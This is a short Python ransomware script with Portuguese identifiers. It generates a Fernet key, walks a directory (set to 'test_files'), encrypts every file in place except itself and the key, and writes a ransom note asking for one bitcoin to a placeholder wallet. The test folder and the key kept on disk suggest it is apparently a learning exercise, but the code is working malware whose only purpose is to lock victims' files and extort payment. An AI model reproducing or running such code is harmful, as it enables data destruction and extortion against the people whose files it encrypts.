from cryptography.fernet import Fernet
import os

def create_key():
    chave = Fernet.generate_key() 
    with open("chave.key", "wb") as chave_file:
        chave_file.write(chave)

def load_key():
    return open("chave.key", "rb").read()

def crypt_archive(arquivo, chave):
    f = Fernet(chave)
    with open(arquivo, "rb") as file:
        dados = file.read()
    dados_encriptados = f.encrypt(dados)
    with open(arquivo, "wb") as file:
        file.write(dados_encriptados)

def find_archives(diretorio):
    lista = []
    for raiz, _,arquivos in os.walk(diretorio):
        for nome in arquivos:
            caminho = os.path.join(raiz, nome)
            if nome != "ransoware.py" and not nome.endswith(".key"):
                lista.append(caminho)
    return lista

def create_rescue_msg():
    with open("READ THIS FILE.txt", "w") as f:
        f.write("I've encrypted all your files. \nTo get the decrypt key, deposit 1 bitcon in the xxxxxxxx wallet")

def main():
    create_key()
    chave = load_key()
    arquivos = find_archives("test_files")
    for arquivo in arquivos:
        crypt_archive(arquivo, chave)
    create_rescue_msg()
    print("Executado com sucesso!")

if __name__ == "__main__":
    main()